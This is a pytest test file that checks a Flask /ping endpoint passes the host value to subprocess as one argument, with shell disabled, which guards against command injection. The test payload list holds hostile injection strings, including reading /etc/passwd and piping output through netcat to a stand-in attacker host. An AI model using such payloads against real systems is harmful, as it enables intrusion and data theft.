from unittest import mock

import pytest

import app as app_module


@pytest.fixture
def client():
    app_module.app.config["TESTING"] = True
    with app_module.app.test_client() as c:
        yield c


def test_ping_uses_argv_list_without_shell(client):
    with mock.patch.object(app_module.subprocess, "check_output", return_value=b"ok") as co:
        resp = client.get("/ping", query_string={"h": "127.0.0.1"})
    assert resp.status_code == 200
    args, kwargs = co.call_args
    assert args[0] == ["ping", "-c1", "--", "127.0.0.1"]
    assert kwargs.get("shell") is False


@pytest.mark.parametrize(
    "payload",
    [
        "127.0.0.1; id",
        "127.0.0.1 && cat /etc/passwd",
        "$(whoami)",
        "`id`",
        "127.0.0.1 | nc attacker 4444",
        "-f",
    ],
)
def test_ping_payload_is_single_argument(client, payload):
    # The payload must be passed verbatim as one argv element, never interpreted by a shell.
    with mock.patch.object(app_module.subprocess, "check_output", return_value=b"") as co:
        client.get("/ping", query_string={"h": payload})
    args, kwargs = co.call_args
    assert isinstance(args[0], list)
    assert args[0][-1] == payload
    assert args[0][-2] == "--"
    assert len(args[0]) == 4
    assert kwargs.get("shell") is False
